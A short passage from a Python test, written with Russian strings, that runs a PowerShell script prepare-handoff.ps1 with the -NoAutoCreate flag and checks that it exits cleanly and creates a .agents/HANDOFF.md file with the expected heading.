    """prepare-handoff.ps1 с флагом -NoAutoCreate обязан создавать .agents/HANDOFF.md и выходить с 0."""
    proj = tmp_path / "handoff_proj"
    proj.mkdir()
    (proj / "PROJECT_STATE.md").write_text("- **Версия**: `v1.0`\n## Следующие Шаги\n1. Сделать интеграцию\n", encoding="utf-8")
    res = run_ps(SCRIPTS / "prepare-handoff.ps1", "-ProjectPath", proj, "-NoAutoCreate")
    assert res.returncode == 0
    handoff_file = proj / ".agents" / "HANDOFF.md"
    assert handoff_file.exists(), "Файл .agents/HANDOFF.md не был создан"
    text = handoff_file.read_text(encoding="utf-8")
    assert "Контекст передачи проекта" in text
